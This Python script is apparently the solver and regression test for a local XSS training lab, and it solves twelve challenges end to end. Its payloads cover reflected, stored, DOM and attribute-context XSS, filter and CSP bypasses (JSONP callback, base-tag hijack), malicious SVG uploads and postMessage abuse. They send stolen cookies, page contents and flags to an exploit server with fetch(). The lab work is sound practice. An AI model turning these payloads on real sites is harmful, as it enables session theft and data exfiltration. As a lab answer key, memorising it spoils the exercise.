#!/usr/bin/env python3
"""Solves every challenge of the XSS lab the intended way, over HTTP only.

    python3 labs/xss/tests/solve.py                  # all twelve
    python3 labs/xss/tests/solve.py search board     # only these

Each payload runs in the browser of somebody else (the lab's victim), sends what it finds to the
exploit server and this script reads it from the server's log. It is the lab's regression test
and, read top to bottom, a compact walkthrough. Spoilers.
"""
import os
import re
import sys
import time
import urllib.parse

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "xss"
APP = os.environ.get("XSS_APP_URL", "http://127.0.0.1:8120")
EXPLOIT = os.environ.get("XSS_EXPLOIT_URL", "http://localhost:8121")
URLS = [APP, EXPLOIT]


def need(condition, message):
    if not condition:
        raise AssertionError(message)


class Attacker:
    """The exploit server: a place to host pages and a log of what came back."""

    def __init__(self):
        self.web = Client(EXPLOIT)
        self.json = {"Accept": "application/json"}

    def store(self, path, body, headers="Content-Type: text/html; charset=utf-8"):
        reply = self.web.post("/_/save", {"path": path, "body": body, "headers": headers}, headers=self.json).json()
        need(reply.get("ok"), "exploit server refused the page: %s" % reply)
        return reply["url"]

    def deliver(self, victim, path):
        reply = self.web.post("/_/deliver", {"victim": victim, "path": path}, headers=self.json).json()
        need(reply.get("ok"), "could not send the victim: %s" % reply)

    def wait_for(self, drop, seconds=40):
        """Blocks until a request for /x/<drop> shows up in the log; returns that log entry."""
        deadline = time.monotonic() + seconds
        while time.monotonic() < deadline:
            for hit in self.web.get("/_/state.json").json()["hits"]:
                if hit["uri"].split("?")[0] == "/x/" + drop:
                    return hit
            time.sleep(0.5)
        raise AssertionError("nothing arrived at %s/x/%s: the payload did not run" % (EXPLOIT, drop))

    def stolen_cookie(self, drop, name="sb_session"):
        hit = self.wait_for(drop)
        query = urllib.parse.unquote(hit["uri"].split("?", 1)[1])
        found = re.search(name + r"=([0-9a-f]{32})", query)
        need(found, "no %s cookie in what came back: %s" % (name, query[:120]))
        return found.group(1)


def drop(name, what="document.cookie"):
    """JavaScript that sends `what` to the exploit server. No quotes other than single ones."""
    return "fetch('%s/x/%s?c='+encodeURIComponent(%s))" % (EXPLOIT, name, what)


def collection_code(token):
    """Use somebody's session: their account page shows the collection code."""
    page = Client(APP).get("/account", headers={"Cookie": "sb_session=" + token})
    need("Collection code" in page.text, "the stolen session does not open an account")
    return page.flag()


def report(url):
    reply = Client(APP).post("/report", {"url": url})
    need("will open the page" in reply.text, "the report was not accepted")


_member = None


def member():
    """One account of our own is enough for everything that needs signing in."""
    global _member
    if _member is None:
        _member = Client(APP)
        name = "solver%d" % (time.time() * 1000 % 10 ** 9)
        page = _member.post("/account/register", {"username": name, "password": "correct-horse", "display": name})
        need("Collection code" in page.text, "sign-up failed")
        _member.name = name
    return _member


# 1 ---------------------------------------------------------------------------------------
def search(attacker):
    """Reflected, straight into the page. The volunteer who reads reports about search opens it."""
    payload = "<script>%s</script>" % drop("search")
    need(payload in Client(APP).get("/search", {"q": payload}).text, "the search term is not reflected as typed")
    report(APP + "/search?q=" + urllib.parse.quote(payload))
    return collection_code(attacker.stolen_cookie("search"))


# 2 ---------------------------------------------------------------------------------------
def letters(attacker):
    """Stored. Oona opens her zine whenever a letter arrives."""
    member().post("/zine/1/letters", {"body": "Lovely issue. <script>%s</script>" % drop("letters")})
    return collection_code(attacker.stolen_cookie("letters"))


# 3 ---------------------------------------------------------------------------------------
def shelf(attacker):
    """Inside an attribute: < and > are encoded, the double quote is not."""
    probe = Client(APP).get("/shelf", {"tag": '"><b>'}).text
    need('value=""&gt;&lt;b&gt;"' in probe, "expected the quote to survive and the brackets to be encoded")
    payload = '" autofocus onfocus="%s' % drop("shelf")
    report(APP + "/shelf?tag=" + urllib.parse.quote(payload))
    return collection_code(attacker.stolen_cookie("shelf"))


# 4 ---------------------------------------------------------------------------------------
def badge(attacker):
    """Inside a JavaScript string. ' becomes \\' but \\ is left alone, so \\' closes the string."""
    probe = Client(APP).get("/badge", {"name": "a'b<c"}).text
    need("var badgeName = 'a\\'b&lt;c';" in probe, "unexpected escaping in the script block")
    payload = "\\';" + drop("badge").replace("'", '"') + "//"
    report(APP + "/badge?name=" + urllib.parse.quote(payload))
    return collection_code(attacker.stolen_cookie("badge"))


# 5 ---------------------------------------------------------------------------------------
def meets(attacker):
    """DOM-based: the fragment never reaches the server, a script writes it with innerHTML."""
    need("innerHTML" in Client(APP).get("/assets/meets.js").text, "meets.js should use innerHTML")
    payload = '<img src=x onerror="%s">' % drop("meets")
    report(APP + "/meets#city=" + urllib.parse.quote(payload))
    return collection_code(attacker.stolen_cookie("meets"))


# 6 ---------------------------------------------------------------------------------------
def website(attacker):
    """A link that only has to contain http://. Bram follows the website link of new members."""
    me = member()
    refused = me.post("/account/profile", {"display": me.name, "website": "javascript:alert(1)"})
    need("needs http://" in refused.text, "a bare javascript: link should be refused")
    me.post("/account/profile", {"display": me.name, "website": "javascript:%s//http://" % drop("website")})
    me.post("/account/verify")
    return collection_code(attacker.stolen_cookie("website"))


def multipart(fields, files):
    boundary = "----solver%d" % (time.time() * 1000)
    out = []
    for name, value in fields:
        out.append('--%s\r\nContent-Disposition: form-data; name="%s"\r\n\r\n%s\r\n' % (boundary, name, value))
    for name, filename, kind, content in files:
        out.append('--%s\r\nContent-Disposition: form-data; name="%s"; filename="%s"\r\nContent-Type: %s\r\n\r\n%s\r\n'
                   % (boundary, name, filename, kind, content))
    out.append("--%s--\r\n" % boundary)
    return "".join(out).encode(), {"Content-Type": "multipart/form-data; boundary=" + boundary}


def list_zine(title, description="", cover=None):
    files = [("cover", "cover.svg", "image/svg+xml", cover)] if cover else []
    body, headers = multipart([("title", title), ("tagline", "test"), ("description", description), ("pages", "8")], files)
    page = member().request("POST", "/account/zines", data=body, headers=headers)
    found = re.search(r"/zine/(\d+)$", page.url)
    need(found, "the zine was not listed")
    return found.group(1), page


# 7 ---------------------------------------------------------------------------------------
def description(attacker):
    """A blacklist: script tags go, and so does any on...= that follows a space. A slash is not a space."""
    _, filtered = list_zine("Filter probe", "<script>alert(1)</script><img src=x onerror=alert(1)>")
    need("<script>alert(1)" not in filtered.text and "onerror=alert(1)" not in filtered.text, "the filter should remove the obvious")
    zine, _ = list_zine("Paper Cuts", "<p>Eight pages about scissors.</p><svg/onload=%s>" % drop("description"))
    member().post("/zine/%s/feature" % zine)
    return collection_code(attacker.stolen_cookie("description"))


# 8 ---------------------------------------------------------------------------------------
def support(attacker):
    """Blind, and the staff cookie is HttpOnly: nothing to steal, so use the session where it is."""
    send = "fetch('%s/x/%%s',{method:'POST',body:%%s})" % EXPLOIT
    # first look around: where am I, what is on the page?
    Client(APP).post("/support", {"name": "x", "message": "<script>%s</script>" % (send % ("support-look", "location+' '+document.cookie+' '+document.body.innerHTML"))})
    seen = attacker.wait_for("support-look")["body"]
    need("/backroom/inbox" in seen and "/backroom/lockers" in seen, "expected the back room's menu in what came back")
    need("sb_staff" not in seen, "the staff cookie should be invisible to scripts")
    # then read the page the menu pointed at, with the staff member's own session
    grab = "fetch('/backroom/lockers').then(r=>r.text()).then(t=>%s)" % (send % ("support", "t"))
    Client(APP).post("/support", {"name": "x", "message": "<script>%s</script>" % grab})
    found = FLAG_RE.search(attacker.wait_for("support")["body"])
    need(found, "no flag in the lockers page")
    return found.group(0)


# 9 ---------------------------------------------------------------------------------------
def board(attacker):
    """script-src 'self' stops inline scripts, not a script whose source is the site's own JSONP."""
    policy = Client(APP).get("/board").headers.get("Content-Security-Policy", "")
    need(policy == "script-src 'self'", "unexpected policy on the board: %s" % policy)
    callback = urllib.parse.quote(drop("board") + "//", safe="")
    member().post("/board", {"body": 'Wanted: staples. <script src="/api/zines?callback=%s"></script>' % callback})
    return collection_code(attacker.stolen_cookie("board"))


# 10 --------------------------------------------------------------------------------------
def cover(attacker):
    """An SVG is a document. Inside <img> it is inert; opened on its own it runs its scripts."""
    picture = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><rect width="10" height="10" fill="#ff5d8f"/><script>%s</script></svg>' % drop("cover")
    _, page = list_zine("Vector Issue", "<p>Scalable.</p>", cover=picture)
    found = re.search(r'src="(/uploads/[0-9a-f]+\.svg)"', page.text)
    need(found, "the uploaded cover is not on the zine page")
    report(APP + found.group(1))
    return collection_code(attacker.stolen_cookie("cover"))


# 11 --------------------------------------------------------------------------------------
def widget(attacker):
    """The widget believes any window that talks to it. Otis clicks, a window opens, a message follows."""
    need("event.origin" not in Client(APP).get("/assets/widget.js").text, "the widget should not check who is talking")
    message = "<img src=x onerror=\"%s\">" % drop("widget")
    page = """<!doctype html><body style="margin:0"><h1 style="height:100vh;margin:0">Free zines. Click anywhere.</h1>
<script>
document.addEventListener('click', function () {
  var shelf = window.open('%s/widget');
  setTimeout(function () { shelf.postMessage({kind: 'shelf-title', title: %s}, '*'); }, 1500);
});
</script></body>""" % (APP, repr(message))
    attacker.store("/free-zines", page)
    attacker.deliver("otis", "/free-zines")
    return collection_code(attacker.stolen_cookie("widget"))


# 12 --------------------------------------------------------------------------------------
def console(attacker):
    """A strict policy with one gap: nothing says where relative URLs point. <base> decides that."""
    policy = Client(APP).get("/members").headers.get("Content-Security-Policy", "")
    need("script-src 'nonce-" in policy and "base-uri" not in policy, "expected a nonce policy without base-uri")
    me = member()
    # the console loads /assets/console.js after the member cards: serve our own from the same path
    script = ("fetch('%s/console/settings').then(r=>r.text()).then(t=>{"
              "location='%s/x/console?c='+encodeURIComponent(t.match(/FLAG\\{[^}]+\\}/)[0])})" % (APP, EXPLOIT))
    attacker.store("/assets/console.js", script, "Content-Type: application/javascript")
    me.post("/account/profile", {"display": '<base href="%s/">' % EXPLOIT})
    me.post("/account/maker-request")
    hit = attacker.wait_for("console")
    found = FLAG_RE.search(urllib.parse.unquote(hit["uri"]))
    need(found, "no flag came back from the console")
    return found.group(0)


CHALLENGES = [
    ("search", search), ("letters", letters), ("shelf", shelf), ("badge", badge), ("meets", meets),
    ("website", website), ("description", description), ("support", support), ("board", board),
    ("cover", cover), ("widget", widget), ("console", console),
]


# What must NOT work.
def isolation():
    problems = []
    me = member()
    for door in ("/backroom/inbox", "/backroom/lockers", "/console/requests", "/console/settings"):
        page = me.get(door)
        if "FLAG{" in page.text or "/login" not in page.url:
            problems.append("a member session opens %s" % door)
    refused = Client(APP).post("/report", {"url": EXPLOIT + "/anything"})
    if "can only look at pages on Staplebound" not in refused.text:
        problems.append("the report form accepts addresses outside the site")
    if "FLAG{" in me.get("/members").text or "FLAG{" in me.get("/member/oona").text:
        problems.append("a collection code is shown on a public page")
    return problems


def solve_all(only=None):
    """Yields (challenge, flag, seconds, error) for each challenge, then one row per isolation problem."""
    attacker = Attacker()
    attacker.web.post("/_/clear", headers=attacker.json)
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver(attacker)
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        yield slug, flag, time.monotonic() - started, error
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        for problem in problems:
            yield "isolation", None, 0.0, problem


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(sys.argv[1:]):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
